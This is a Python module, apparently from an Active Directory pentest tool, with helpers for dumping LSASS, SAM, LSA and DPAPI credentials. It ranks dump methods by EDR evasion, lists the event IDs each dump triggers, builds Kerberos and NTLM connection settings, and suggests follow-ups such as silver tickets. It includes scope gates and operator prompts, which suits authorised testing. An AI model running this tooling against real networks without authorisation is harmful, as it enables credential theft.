"""Credential dump helpers for the CLI.

This module contains all credential and data extraction operations (dumps),
regardless of the protocol used (SMB, WinRM, Impacket, etc.).

Scope:
- Registry dumps (SAM/SECURITY/SYSTEM hives)
- LSA secrets extraction
- SAM database dumps
- DPAPI credential extraction
- LSASS memory dumps
- Hash extraction from dumped data

Module structure:
- `run_dump_*` functions: Build commands and orchestrate dump operations
- `execute_dump_*` functions: Execute commands and process output to extract credentials

All dump-related logic (command construction, execution, and output processing)
is centralized in this module for consistency and maintainability.
"""

from __future__ import annotations

from adscan_core import prompt_events as _prompt_events

from dataclasses import dataclass
from contextlib import contextmanager
from pathlib import Path
from typing import TYPE_CHECKING, Any, Callable
import asyncio
import functools
import os
import re
import time

from rich.prompt import Confirm

if TYPE_CHECKING:
    from adscan_internal.cli.repl_args import ReplArgumentParser

from adscan_core.reporting.attack_path_execution_events import (
    FOLLOWUP_CREDENTIAL_REUSE_VALIDATION,
)
from adscan_internal.services.attack_path_execution_run import (
    run_after_step_settles,
    store_then_crack_after_step,
)
from adscan_internal.services.endpoint_defense_attempts import (
    outcome_for,
    record_attempt,
    record_endpoint_defense_for_domain,
)
from adscan_internal.services.exploitation.endpoint_posture import (
    ENDPOINT_POSTURE_BADGE_LEGEND,
    endpoint_posture_badge,
    probe_endpoint_posture,
    render_edr_interference_hint,
)
from adscan_internal import (
    print_error,
    print_exception,
    print_info,
    print_info_table,
    print_info_debug,
    print_info_verbose,
    print_instruction,
    print_panel,
    print_success,
    print_warning,
    print_operation_header,
    telemetry,
)
from adscan_internal.services.exploitation.lsass import (
    parse_pypykatz_credentials,
)
from adscan_internal.rich_output import (
    ScanProgressTracker,
    confirm_operation,
)
from adscan_internal.rich_output import mark_sensitive
from adscan_core.rich_output import prompt_ask
from adscan_internal.text_utils import strip_ansi_codes
from adscan_internal.workspaces.computers import (
    consume_service_targeting_fallback_notice,
    resolve_domain_service_target_file,
)
from adscan_internal.workspaces.subpaths import domain_relpath


from adscan_internal.services.exploitation.native_dump_service import (
    NativeDumpService,
    derive_dpapi_posture_notes,
    derive_registry_posture_notes,
)
from adscan_internal.services.exploitation.dpapi_native_dump import (
    DpapiNativeDumpService,
    DpapiDumpResult as DpapiFullDumpResult,
)
from adscan_internal.services.exploitation.dump_display import (
    DumpDisplay,
    CredentialType,
)
from adscan_internal.services.lsa_secret_attribution import (
    LsaHarvestGroup,
    build_lsa_harvest,
)
from adscan_internal.services.smb_transport import SMBConfig
from adscan_internal.services.async_bridge import run_async_sync

from rich.table import Table
from rich.panel import Panel
from rich import box as rbox
from rich.console import Console as RichConsole
from rich.progress import (
    BarColumn,
    MofNCompleteColumn,
    Progress,
    SpinnerColumn,
    TextColumn,
    TimeElapsedColumn,
)
from rich.text import Text as RichText

from adscan_internal.services.exploitation.host_fingerprint_service import (
    HostFingerprint,
)
from adscan_internal.services.host_reachability_filter import (
    filter_reachable_hosts,
    print_reachability_summary,
    scope_excluded_hosts,
    render_no_reachable_panel,
)
from adscan_internal.services.smb_privilege import (
    SMBPrivilegeStatus,
    check_smb_privilege_batch,
    local_account_privilege_config,
)
from adscan_core.scan_control.fanout import SweepCoverage, run_stoppable_fanout
from adscan_internal.services.engagement_scope_targets import (
    fanout_scope_gate,
    host_contact_gate,
    prepare_targets_for_scope,
)
from adscan_internal.services.engagement_scope import (
    ScopePartition,
    partition_hosts_in_domain_scope,
    partition_targets_in_scope,
    require_host_in_scope,
)
from adscan_internal.services.sweep_stop import (
    announce_not_checked,
    finish_sweep_step,
    note_outside_scope,
    sweep_step,
)
from adscan_internal.services.exploitation.lsass_orchestrator import (
    LsassMethod,
    LsassMethodSelector,
    LsassDumpOrchestrator,
    derive_lsass_posture_notes,
    lsass_interrupted_on_every_low_footprint_method,
    _ALL_METHODS,
)
from adscan_internal.workspaces.edr_intelligence import EdrIntelligence
from adscan_core.rich_output_collection import (
    SessionHeader,
    SessionLootCard,
    print_session_header,
    print_session_loot_card,
)
from adscan_core.theme import (
    COLOR_AMBER,
    COLOR_CRIMSON,
    COLOR_MUTED,
    COLOR_SAGE,
    COLOR_STEEL,
)

# ---------------------------------------------------------------------------
# Operator Dark palette  -  mapped onto adscan_core.theme semantic slots so
# the dump UX participates in the global ADscan palette and a single theme
# refresh propagates everywhere. Local aliases stay short for the
# high-frequency call sites below.
#
# Slot mapping (semantic -> file alias):
#   COLOR_SAGE    -> _ACID    : success, recovered credentials, yes
#   COLOR_STEEL   -> _ICE     : structural info, host names, section accents
#   COLOR_AMBER   -> _AMBER   : caution, OPSEC warnings, uploads
#   COLOR_CRIMSON -> _LAVA    : failure, EDR catch, high-severity actions
#   COLOR_MUTED   -> _MUTED   : secondary labels, pending, metadata
# ---------------------------------------------------------------------------
_ACID = COLOR_SAGE
_ICE = COLOR_STEEL
_AMBER = COLOR_AMBER
_LAVA = COLOR_CRIMSON
_MUTED = COLOR_MUTED

_CONSOLE = RichConsole()


def _render_fingerprint_panel(fp: HostFingerprint, ranked: list[LsassMethod]) -> None:
    """Print host security posture panel + ranked method table."""
    if fp.ppl_level is None:
        ppl_label = f"[{_MUTED}]not read[/{_MUTED}]"
    elif fp.ppl_level == 0:
        ppl_label = f"[{_ACID}]off[/{_ACID}]"
    elif fp.ppl_level == 1:
        ppl_label = f"[{_LAVA}]RunAsPPL=1  (PPL enabled)[/{_LAVA}]"
    else:
        ppl_label = f"[{_LAVA}]RunAsPPL={fp.ppl_level}  (PPLLsa)[/{_LAVA}]"

    lines: list[str] = [
        f"[{_MUTED}]  Host    [/{_MUTED}] [{_ICE}]{fp.target_ip}[/{_ICE}]",
        f"[{_MUTED}]  PPL     [/{_MUTED}] {ppl_label}",
    ]

    if fp.detected_products:
        for p in fp.detected_products:
            cat_color = _LAVA if p.category == "edr" else _AMBER
            cat_badge = f"[bold {cat_color}]{'EDR' if p.category == 'edr' else ' AV '}[/bold {cat_color}]"
            if p.active:
                state = f"[{_LAVA}]● ACTIVE[/{_LAVA}]"
            elif p.running and not p.realtime_protection:
                state = f"[{_AMBER}]○ running  RTP off[/{_AMBER}]"
            else:
                state = f"[{_MUTED}]○ installed  inactive[/{_MUTED}]"
            lines.append(f"  {cat_badge}  [bold]{p.name}[/bold]  {state}")
    else:
        lines.append(
            f"[{_MUTED}]  AV/EDR  [/{_MUTED}] [{_ACID}]none detected[/{_ACID}]"
        )

    # Selected method rationale line
    if ranked:
        best = ranked[0]
        reasons: list[str] = []
        if fp.ppl_enabled is True and best.ppl_safe:
            reasons.append("PPL-safe")
        if not best.needs_upload:
            reasons.append("no upload")
        if not fp.has_edr and fp.ppl_enabled is False:
            reasons.append("clean host → LOTL preferred")
        rationale = "  ·  ".join(reasons) if reasons else best.description[:60]
        lines.append("")
        lines.append(
            f"[{_MUTED}]  Selected[/{_MUTED}] [{_ACID}]{best.display}[/{_ACID}]"
            f"  [{_MUTED}]({rationale})[/{_MUTED}]"
        )

    _CONSOLE.print(
        Panel(
            "\n".join(lines),
            title=f"[bold {_ICE}]◉  Host Intel[/bold {_ICE}]",
            subtitle=f"[{_MUTED}]{fp.elapsed_s:.1f}s[/{_MUTED}]",
            border_style=_ICE,
            padding=(0, 1),
        )
    )

    # Ranked methods table (compact: show top 5 only)
    table = Table(
        box=rbox.SIMPLE,
        show_header=True,
        header_style=f"bold {_ICE}",
        pad_edge=False,
        show_edge=False,
    )
    table.add_column("#", style=_MUTED, width=3)
    table.add_column("Method", style="bold white", min_width=30)
    table.add_column("PPL", width=5, justify="center")
    table.add_column("Upload", width=7, justify="center")
    table.add_column("OPSEC", width=7)

    for i, m in enumerate(ranked[:5], 1):
        ppl_cell = f"[{_ACID}]✓[/{_ACID}]" if m.ppl_safe else f"[{_LAVA}]✗[/{_LAVA}]"
        upload_cell = (
            f"[{_AMBER}]yes[/{_AMBER}]" if m.needs_upload else f"[{_ACID}]no[/{_ACID}]"
        )
        opsec_color = (
            _ACID if m.opsec_score >= 4 else (_AMBER if m.opsec_score >= 3 else _LAVA)
        )
        opsec_bar = f"[{opsec_color}]{'█' * m.opsec_score}[/{opsec_color}][{_MUTED}]{'░' * (5 - m.opsec_score)}[/{_MUTED}]"
        if i == 1:
            num = f"[bold {_ACID}]→[/bold {_ACID}]"
            name_cell = f"[bold {_ACID}]{m.display}[/bold {_ACID}]"
        else:
            num = f"[{_MUTED}]{i}[/{_MUTED}]"
            name_cell = f"[{_MUTED}]{m.display}[/{_MUTED}]"
        table.add_row(num, name_cell, ppl_cell, upload_cell, opsec_bar)

    _CONSOLE.print(table)


def _prompt_method_confirm(ranked: list[LsassMethod]) -> LsassMethod | None:
    """Ask operator to confirm or override the selected method.

    Returns the method to use, or None if the operator chose to abort.
    Accepts: Enter (confirm), 1-N (pick method by rank), q (quit).
    """
    best = ranked[0]
    upload_tag = f"  [{_AMBER}]↑ uploads binary[/{_AMBER}]" if best.needs_upload else ""
    _CONSOLE.print(
        f"\n  [{_MUTED}]Selected[/{_MUTED}]  [{_ACID}]{best.display}[/{_ACID}]{upload_tag}"
    )
    n = min(len(ranked), 7)
    _CONSOLE.print(
        f"  [{_MUTED}]Enter[/{_MUTED}] to confirm"
        f"  [{_MUTED}]·[/{_MUTED}]  [{_MUTED}]1-{n}[/{_MUTED}] to pick"
        f"  [{_MUTED}]·[/{_MUTED}]  [{_MUTED}]q[/{_MUTED}] to quit\n"
    )
    answer = _prompt_events.ask_as("dumps.prompt_method_confirm", prompt_ask)(
        "  Dump method (Enter to confirm)", default="y", console=_CONSOLE
    ).strip().lower()
    if answer in ("q", "quit", "n", "no", "0"):
        return None
    if answer.isdigit():
        idx = int(answer) - 1
        if 0 <= idx < len(ranked):
            return ranked[idx]
    return best


def _make_method_failed_gate(
    ranked: list[LsassMethod],
) -> Callable[[LsassMethod, "LsassMethod | None"], bool]:
    """Return a mid-cascade gate callback for interactive single-host dumps.

    After each failed attempt, asks the operator whether to try the next method.
    Skips the prompt when no further methods remain (let the orchestrator handle
    the exhausted-methods result).
    """
    from rich.prompt import Confirm as _RConfirm

    def _gate(failed: LsassMethod, next_method: LsassMethod | None) -> bool:
        if next_method is None:
            return True  # nothing left to ask; let orchestrator produce the failure result
        upload_tag = (
            f"  [{_AMBER}](uploads binary)[/{_AMBER}]"
            if next_method.needs_upload
            else ""
        )
        _CONSOLE.print(
            f"\n  [{_AMBER}]↻[/{_AMBER}]  Next: [{_ACID}]{next_method.display}[/{_ACID}]{upload_tag}"
        )
        return _RConfirm.ask(
            f"  [{_ICE}]Try it?[/{_ICE}]", default=True, console=_CONSOLE
        )

    return _gate


def _render_catch_alert(method_name: str, product: str) -> None:
    _CONSOLE.print(
        Panel(
            f"[{_LAVA}]Method [bold]{method_name}[/bold] was caught by [bold]{product}[/bold].[/{_LAVA}]\n"
            f"[{_MUTED}]Catch recorded. Future attempts against hosts with {product} will be warned.[/{_MUTED}]",
            title=f"[bold {_LAVA}]⚠ AV/EDR CATCH DETECTED[/bold {_LAVA}]",
            border_style=_LAVA,
        )
    )


def _render_global_edr_warnings(warnings: list[str]) -> None:
    if not warnings:
        return
    body = "\n".join(f"[{_AMBER}]• {w}[/{_AMBER}]" for w in warnings)
    _CONSOLE.print(
        Panel(
            body,
            title=f"[bold {_AMBER}]◈ Global EDR Intelligence[/bold {_AMBER}]",
            border_style=_AMBER,
        )
    )


# ---------------------------------------------------------------------------
# OPSEC disclosure gates  -  every dump path discloses Windows event telemetry
# before any confirmation prompt. Severity-matched per tui-design Dialogs:
# reversible / moderate / severe.
# ---------------------------------------------------------------------------
_OPSEC_PROFILES: dict[str, dict[str, Any]] = {
    "lsass": {
        "severity": "severe",
        "icon": "▲",
        "border": _LAVA,
        "summary": "Highly logged. Triggers Microsoft Defender / MDE / MDI alerts.",
        "events": [
            "4688  -  process creation (comsvcs.dll / rundll32 / handle pivot)",
            "4663  -  object access on lsass.exe",
            "Sysmon 10  -  process access of lsass.exe (most SOCs alert on this)",
            "MDI / MDE  -  \"Suspicious LSASS access\" telemetry",
        ],
        "blast": "Single host. Drops a temporary file on ADMIN$ before retrieval.",
    },
    "sam": {
        "severity": "moderate",
        "icon": "●",
        "border": _AMBER,
        "summary": "Backup Operators path. Visible via remote registry telemetry.",
        "events": [
            "4624 / 4672  -  logon + special-privileges assigned (SeBackup)",
            "4656 / 4663  -  registry hive open with REG_OPTION_BACKUP_RESTORE",
            "Sysmon 12 / 13  -  registry create / value-set on SAM key",
        ],
        "blast": "Reads SAM + SYSTEM hives via RRP. No binary upload.",
    },
    "lsa": {
        "severity": "moderate",
        "icon": "●",
        "border": _AMBER,
        "summary": "SECURITY hive read via remote registry; cached secrets exposed.",
        "events": [
            "4624 / 4672  -  logon + special-privileges assigned",
            "4656 / 4663  -  registry hive open against SECURITY",
            "Sysmon 12 / 13  -  registry telemetry on SECURITY key",
        ],
        "blast": "Reads SECURITY + SYSTEM hives via RRP. No binary upload.",
    },
    "dpapi": {
        "severity": "low",
        "icon": "○",
        "border": _ICE,
        "summary": "Reads DPAPI material; quiet on EDR unless DA backup-key route fails over.",
        "events": [
            "4624  -  logon to the DC (DA route) or target host (non-DA route)",
            "5145  -  SMB share access on ADMIN$ for masterkey retrieval",
        ],
        "blast": "DA route: reads backup-key PVK from DC. Non-DA route: per-user masterkeys only.",
    },
    "registry": {
        "severity": "moderate",
        "icon": "●",
        "border": _AMBER,
        "summary": "Same surface as SAM + LSA combined against the PDC.",
        "events": [
            "4624 / 4672  -  logon + special-privileges assigned (SeBackup)",
            "4656 / 4663  -  registry hive open against SAM, SECURITY, SYSTEM",
        ],
        "blast": "Reads three hives from the PDC via RRP. No binary upload.",
    },
}


def _render_opsec_panel(dump_kind: str, *, target_label: str) -> None:
    """Print an OPSEC disclosure panel before any dump-action confirmation.

    Discloses the Windows event IDs the operation will plausibly trigger,
    the blast radius, and a one-line severity summary. Color + leading
    glyph pairing keeps the panel readable under NO_COLOR.
    """
    profile = _OPSEC_PROFILES.get(dump_kind.lower())
    if not profile:
        return

    severity = profile["severity"]
    icon = profile["icon"]
    border = profile["border"]
    sev_label = {
        "severe": f"[bold {_LAVA}]SEVERE[/bold {_LAVA}]",
        "moderate": f"[bold {_AMBER}]MODERATE[/bold {_AMBER}]",
        "low": f"[bold {_ICE}]LOW[/bold {_ICE}]",
    }[severity]

    lines: list[str] = [
        f"[{_MUTED}]  Target    [/{_MUTED}] {target_label}",
        f"[{_MUTED}]  Severity  [/{_MUTED}] {sev_label}  [{_MUTED}]{profile['summary']}[/{_MUTED}]",
        f"[{_MUTED}]  Blast     [/{_MUTED}] [{_MUTED}]{profile['blast']}[/{_MUTED}]",
        "",
        f"[bold {border}]  Telemetry this will plausibly trigger[/bold {border}]",
    ]
    for ev in profile["events"]:
        lines.append(f"[{_MUTED}]    {icon}  {ev}[/{_MUTED}]")

    _CONSOLE.print(
        Panel(
            "\n".join(lines),
            title=f"[bold {border}]{icon}  {dump_kind.upper()} Dump  ·  OPSEC[/bold {border}]",
            border_style=border,
            padding=(0, 1),
        )
    )


def _confirm_severe_lsass(target_label: str, host: str) -> bool:
    """Severity-matched LSASS gate. Operator must explicitly type the host
    short name (or `y` as a soft confirm) to proceed.

    Per tui-design Dialogs table: severe / irreversible actions require an
    explicit resource-name input, not a default-yes. LSASS is the loudest
    Windows telemetry surface in the dump catalog; the gate exists to keep
    accidental keystrokes from generating SOC tickets.
    """
    short = (host.split(".")[0] if host else "").strip()
    if not short or short.lower() in {"all", "all hosts"}:
        # Bulk path has its own confirmation panel; fall through to a simple yes.
        return _prompt_events.ask_as("dumps.confirm_severe_lsass.proceed_lsass_dump", Confirm.ask)(
            f"  [{_LAVA}]Proceed with LSASS dump?[/{_LAVA}]",
            default=False,
            console=_CONSOLE,
        )

    _CONSOLE.print(
        f"\n  [{_MUTED}]Type [/{_MUTED}][bold {_LAVA}]{short}[/bold {_LAVA}]"
        f"  [{_MUTED}]to confirm, or [/{_MUTED}][bold {_LAVA}]y[/bold {_LAVA}]"
        f"  [{_MUTED}]to override the gate, or Enter to abort.[/{_MUTED}]"
    )
    # Explicit safe default: "n" aborts. An empty default rendered as a blank
    # "(auto: )" in non-interactive runs, hiding what the gate resolved to.
    answer = _prompt_events.ask_as("dumps.confirm_severe_lsass.confirm_lsass_dump", prompt_ask)(
        f"  Confirm LSASS dump on {short}?", default="n", console=_CONSOLE
    ).strip()
    if not answer:
        return False
    return answer == short or answer.lower() in {"y", "yes"}


def _render_bulk_next_hint(
    dump_kind: str,
    *,
    finding_count: int,
    succeeded: int,
    domain: str | None = None,
    extra: str | None = None,
) -> None:
    """Action-oriented `Next:` hint shown after a bulk summary.

    Verdict-first language: leads with what was recovered (`{finding_count}
    credentials`) and points the operator at the most useful next step
    instead of leaving them at an empty prompt.

    ``domain`` is interpolated into command suggestions so the operator
    can copy-paste the hint verbatim. When the caller has no domain
    context the literal ``<domain>`` placeholder is shown — never the
    bare ``attack_paths owned`` form, which would parse as ``domain=owned``
    and fail at runtime.
    """
    kind = dump_kind.upper()
    # Use the literal placeholder only as a last resort — every bulk
    # dump entrypoint owns a `domain` parameter, so this branch is
    # defensive against a future caller that forgets to pass it.
    domain_token = (domain or "").strip() or "<domain>"
    if finding_count == 0 and succeeded == 0:
        hint = (
            "Verify reachability and credentials; check the OPSEC panel for "
            "which event IDs would have fired if auth had landed."
        )
    elif finding_count == 0:
        hint = (
            f"Auth landed on {succeeded} host(s) but no credentials were "
            "recovered. Try a different dump kind or rotate identities."
        )
    elif kind == "SAM":
        hint = (
            "Use the reuse matrix above to spot multi-host admins, then run "
            f"`attack_paths {domain_token} owned` to materialize the new edges."
        )
    elif kind == "LSA":
        hint = (
            "Machine-account hashes can be used for silver tickets or RBCD; "
            "try `kerberoast` or `hassession` from any DC$."
        )
    elif kind == "DPAPI":
        hint = (
            "Backup-key GUIDs above unlock per-user masterkeys; pair with a "
            "DPAPI credential dump from the same host."
        )
    elif kind == "LSASS":
        hint = (
            "Recovered identities are now in the credential store; run "
            f"`attack_paths {domain_token} owned` and check if any cred is DA-eligible."
        )
    else:
        hint = "Continue with the next attack-path action."

    if extra:
        hint = f"{hint}  {extra}"

    _CONSOLE.print(
        f"  [{_MUTED}][bold]Next:[/bold]  {hint}[/{_MUTED}]\n"
    )



def _load_dump_ip_hostname_inventory(shell: Any, domain: str) -> dict | None:
    """Load the workspace IP→hostname inventory for one domain, if available."""
    workspace_dir = getattr(shell, "current_workspace_dir", None) or ""
    domains_dir = getattr(shell, "domains_dir", None) or ""
    if not workspace_dir or not domains_dir:
        return None
    try:
        from adscan_internal.services.kerberos_hostname_inventory import (
            load_workspace_ip_hostname_inventory,
        )

        return (
            load_workspace_ip_hostname_inventory(
                workspace_dir=workspace_dir,
                domains_dir=domains_dir,
                domain=domain,
            )
            or None
        )
    except Exception:  # noqa: BLE001 - inventory is best-effort
        return None


def _build_smb_config_from_shell(shell: Any, host: str, domain: str) -> SMBConfig:
    """Build an SMBConfig from the shell's current credential context.

    Used by the native dump path to build an aiosmb connection without any
    subprocess-based credential dumping dependency.

    ``host`` may be an IP. Kerberos service tickets cannot bind to ``cifs/<ip>``,
    so we route the (possibly-IP) target through the centralized
    :func:`resolve_spn_or_decide_ntlm` helper: it resolves the host FQDN from the
    workspace inventory / ``domains_data`` for the SPN, and when no FQDN is
    recoverable it decides whether NTLM is a permitted fallback (posture-gated).
    Without this the dump aborted with "Kerberos cannot use IP address as the
    service SPN host" against any lateral host reached only by IP.
    """
    from adscan_internal.models.domain import resolve_dc_ip, resolve_dns_server
    from adscan_internal.services.domain_posture import get_posture
    from adscan_internal.services.kerberos_spn_resolution import (
        resolve_spn_or_decide_ntlm,
    )

    creds = getattr(shell, "current_creds", None) or {}
    domains_data = getattr(shell, "domains_data", None) or {}
    inventory = _load_dump_ip_hostname_inventory(shell, domain)
    try:
        posture_snapshot = get_posture(domains_data, domain=domain)
    except Exception:  # noqa: BLE001 - posture read is best-effort
        posture_snapshot = None

    resolved_dc_ip = None
    try:
        resolved_dc_ip = resolve_dc_ip(domains_data.get(domain) or {})
    except Exception:  # noqa: BLE001
        resolved_dc_ip = None
    # The Kerberos KDC is ALWAYS the domain's DC — never the target host. When
    # dumping a lateral member server (e.g. BRAAVOS) the target host is not a
    # KDC, so falling back to it makes Kerberos try to reach a KDC on port 88 of
    # the member (ECONNREFUSED). See CLAUDE.md § "DC/KDC IP from domains_data —
    # always resolve_dc_ip()": a silent None must NOT degrade to the target IP.
    kdc_ip = (
        resolved_dc_ip
        or creds.get("dc_ip")
        or getattr(shell, "current_dc_ip", None)
    )
    is_dc_target = bool(
        host and resolved_dc_ip and str(host).strip() == str(resolved_dc_ip).strip()
    )

    resolution = resolve_spn_or_decide_ntlm(
        target_host=host,
        domain=domain,
        domains_data=domains_data,
        ip_hostname_inventory=inventory,
        resolver_ip=kdc_ip,
        posture_snapshot=posture_snapshot,
        is_dc_target=is_dc_target,
    )

    # Original Kerberos intent from the credential material (ccache/aes ⇒ Kerberos).
    wants_kerberos = bool(creds.get("ccache_path") or creds.get("aes_key"))
    has_ntlm_cred = bool(creds.get("password") or creds.get("nt_hash"))

    # A LOCAL-scope credential (the islocal dump path sets auth_domain="") is a
    # local SAM account, NOT a domain principal — it cannot obtain a Kerberos
    # TGT, so it must authenticate over NTLM regardless of the Kerberos-first
    # posture. Domain credentials (auth_domain set) keep the Kerberos-first
    # logic below untouched.
    force_ntlm_local = ("auth_domain" in creds) and not str(
        creds.get("auth_domain") or ""
    ).strip()

    if resolution.kerberos_viable:
        spn_host = resolution.spn_host
        use_kerberos = wants_kerberos
    else:
        # No FQDN for the SPN. Use NTLM when we hold an NTLM-capable credential
        # and posture has not observed NTLM disabled (HIGH). Otherwise leave the
        # original intent and let the transport surface a clear error — never
        # silently request cifs/<ip>, which the KDC rejects.
        spn_host = host
        if has_ntlm_cred and resolution.ntlm_fallback_ok:
            use_kerberos = False
        else:
            use_kerberos = wants_kerberos
        print_info_debug(
            f"[dump] SMB SPN resolution for {host}: {resolution.reason}; "
            f"use_kerberos={use_kerberos} has_ntlm_cred={has_ntlm_cred}"
        )

    if force_ntlm_local and use_kerberos:
        use_kerberos = False
        print_info_debug(
            f"[dump] local-scope credential on {host} → forcing NTLM "
            "(a local SAM account cannot obtain a Kerberos TGT)"
        )

    # --- Per-principal Kerberos credential resolution (anti-hijack) -------- #
    # When Kerberos resolves true but no explicit ccache/aes is in scope, the
    # SMB transport would otherwise fall back to the ambient $KRB5CCNAME — i.e.
    # bind as whoever's TGT is active (the DA after a DCSync), NOT the requested
    # principal. This is the daenerys-as-administrator hijack on the dump path,
    # whose blast radius is DCSync / secretsdump / lateral / lsass. Resolve a
    # ccache for THIS exact principal, scoped-ticket-first.
    ccache_override = creds.get("ccache_path")
    exec_username = str(creds.get("username") or "").strip()
    cred_auth_domain = str(creds.get("auth_domain") or domain or "").strip()
    if (
        use_kerberos
        and not str(ccache_override or "").strip()
        and not str(creds.get("aes_key") or "").strip()
        and exec_username
        and cred_auth_domain
    ):
        ccache_override = _resolve_dump_kerberos_ccache(
            shell,
            domain=cred_auth_domain,
            username=exec_username,
            password=creds.get("password"),
            target_host=host,
            dc_ip=kdc_ip,
        )
        if not str(ccache_override or "").strip():
            # No per-principal ccache could be produced (mint failed, no scoped
            # ticket). Fall back to NTLM when we hold an NTLM-capable secret
            # rather than letting the transport bind as the ambient principal.
            if has_ntlm_cred:
                use_kerberos = False
                print_info_debug(
                    f"[dump] no per-user ccache for "
                    f"{mark_sensitive(exec_username, 'user')} on "
                    f"{mark_sensitive(host, 'host')}; forcing NTLM (refusing the "
                    "ambient $KRB5CCNAME principal)"
                )
            else:
                print_warning(
                    "Could not obtain a Kerberos ticket for "
                    f"{mark_sensitive(exec_username, 'user')} and no NTLM secret "
                    "is available; the dump may fail to authenticate as the "
                    "intended principal."
                )

    # A local-scope credential must present the HOST's own account domain, not
    # the AD domain: with the AD domain in the NTLMSSP domain field the target
    # forwards the logon to a domain controller and never consults its own SAM,
    # so the correct account name and the correct password still fail. The
    # sentinel that reaches here is an empty ``auth_domain`` (set by
    # ``_temporary_dump_creds`` for ``islocal=true``); the host is only known at
    # this point, which is why the translation happens here.
    if force_ntlm_local:
        from adscan_internal.services.smb_privilege import (  # noqa: PLC0415
            local_account_logon_domain,
        )

        effective_auth_domain = local_account_logon_domain(spn_host or host)
        print_info_debug(
            f"[dump] local-scope credential on {host} → NTLM logon domain "
            f"{mark_sensitive(effective_auth_domain, 'domain')}"
        )
    else:
        effective_auth_domain = creds.get("auth_domain") or domain

    return SMBConfig(
        target_ip=host,
        target_hostname=spn_host,
        domain=domain,
        auth_domain=effective_auth_domain,
        is_local_account=force_ntlm_local,
        username=creds.get("username"),
        password=creds.get("password"),
        nt_hash=creds.get("nt_hash"),
        aes_key=creds.get("aes_key"),
        ccache_path=ccache_override,
        use_kerberos=use_kerberos,
        kdc_ip=kdc_ip,
        # Split-DC/DNS (issue #15): resolve the target host FQDN/A-records via the
        # separate AD DNS server when one is configured; None -> the DC resolves,
        # byte-identical to before.
        dns_server=resolve_dns_server(domains_data.get(domain) or {}),
        ip_hostname_inventory=inventory,
        posture_snapshot=posture_snapshot,
    )


def _resolve_dump_kerberos_ccache(
    shell: Any,
    *,
    domain: str,
    username: str,
    password: str | None,
    target_host: str,
    dc_ip: str | None,
) -> str | None:
    """Resolve a per-principal Kerberos ccache for a dump, scoped-ticket-first.

    Precedence (matches CLAUDE.md § "Credential storage" rule #2 + the
    capability-bearing axis):

    1. A scoped :class:`ServiceTicket` matching ``target_host`` (S4U2Proxy /
       RBCD / constrained-delegation / silver). Used AS-IS — never re-minted;
       its ``impersonated_user`` principal mismatch is intentional.
    2. A capability-bearing ccache marked for ``username`` (ESC13 PAC-TGT with a
       synthetic group SID). Used AS-IS — re-minting would drop the SID.
    3. Otherwise mint a fresh per-user TGT via the SSOT ``ensure_user_ccache``.

    Returns the ccache path, or ``None`` when nothing usable could be produced
    (the caller then drops to NTLM rather than the ambient principal).
    """
    from adscan_internal.services.credential_store_service import (
        get_capability_bearing_ccache,
        resolve_scoped_ticket_for_host,
    )

    domains_data = getattr(shell, "domains_data", None) or {}

    # 1) Scoped service ticket for THIS host — use as-is (do not mint).
    try:
        scoped = resolve_scoped_ticket_for_host(
            shell, domain=domain, host=target_host, service="cifs"
        )
    except Exception:  # noqa: BLE001 — best-effort scoped lookup
        scoped = None
    if scoped:
        _impersonated, scoped_ccache = scoped
        if str(scoped_ccache or "").strip():
            print_info_debug(
                f"[dump] using scoped service ticket for "
                f"{mark_sensitive(target_host, 'host')} (impersonation ticket — "
                "not re-minted)"
            )
            return str(scoped_ccache).strip()

    # 2) Capability-bearing ccache marked for this user — use as-is (do not mint).
    capability_ccache = get_capability_bearing_ccache(
        domains_data, domain=domain, username=username
    )
    if str(capability_ccache or "").strip():
        print_info_debug(
            f"[dump] using capability-bearing ccache for "
            f"{mark_sensitive(username, 'user')} (ESC13 PAC-TGT — not re-minted)"
        )
        return str(capability_ccache).strip()

    # 3) Generic principal — mint a fresh per-user TGT (SSOT).
    from adscan_internal.services.kerberos_ticket_service import ensure_user_ccache

    try:
        return ensure_user_ccache(
            shell,
            user=username,
            domain=domain,
            credential=(str(password).strip() or None) if password is not None else None,
            dc_ip=str(dc_ip or "").strip() or None,
        )
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_info_debug(
            "[dump] ensure_user_ccache failed for "
            f"{mark_sensitive(username, 'user')}: {exc}"
        )
        return None


def _run_native_async(coro: Any) -> Any:
    """Run an async coroutine from sync code, with event-loop fallback."""
    return run_async_sync(coro)


def _native_dump_supported(shell: Any, host: str) -> bool:
    """Return True when the native fast-path can run for this target."""
    if _is_bulk_dump_target(host):
        return False
    if not host or str(host).strip().lower() == "all":
        return False
    creds = getattr(shell, "current_creds", None) or {}
    # Need at least one usable secret.
    if not (
        creds.get("password")
        or creds.get("nt_hash")
        or creds.get("aes_key")
        or creds.get("ccache_path")
    ):
        return False
    if not creds.get("username"):
        return False
    return True


def _explicit_native_dump_supported(*, host: str, username: str, secret: str) -> bool:
    """Return True when explicit CLI dump credentials can use native SMB."""
    if _is_bulk_dump_target(host):
        return False
    if not host or str(host).strip().lower() in {"all", "all hosts"}:
        return False
    if not str(username or "").strip():
        return False
    return bool(str(secret or "").strip())


def _credential_secret_fields(secret: str) -> dict[str, str | None]:
    """Map one CLI credential value to password/hash/ccache fields."""
    secret_clean = str(secret or "").strip()
    if secret_clean.lower().endswith(".ccache"):
        return {
            "password": None,
            "nt_hash": None,
            "aes_key": None,
            "ccache_path": secret_clean,
        }
    if len(secret_clean) == 32 and all(
        char in "0123456789abcdefABCDEF" for char in secret_clean
    ):
        return {
            "password": None,
            "nt_hash": secret_clean,
            "aes_key": None,
            "ccache_path": None,
        }
    if len(secret_clean) in {32, 64} and all(
        char in "0123456789abcdefABCDEF" for char in secret_clean
    ):
        return {
            "password": None,
            "nt_hash": None,
            "aes_key": secret_clean,
            "ccache_path": None,
        }
    return {
        "password": secret_clean,
        "nt_hash": None,
        "aes_key": None,
        "ccache_path": None,
    }


@contextmanager
def _temporary_dump_creds(
    shell: Any,
    *,
    domain: str,
    username: str,
    secret: str,
    islocal: str | None,
) -> Any:
    """Temporarily expose explicit dump credentials to native dump helpers."""
    previous = getattr(shell, "current_creds", None)
    secret_fields = _credential_secret_fields(secret)
    current = dict(previous or {})
    current.update(
        {
            "username": username,
            "auth_domain": "" if str(islocal).lower() == "true" else domain,
            **secret_fields,
        }
    )
    # For machine accounts (username ending with "$"), enrich current_creds
    # with the AES-256 key derived from the raw Kerberos password (stored in
    # credentials_meta during persist_machine_account_credential).  Without
    # this, AES-only DCs reject the SMB auth because current_creds["aes_key"]
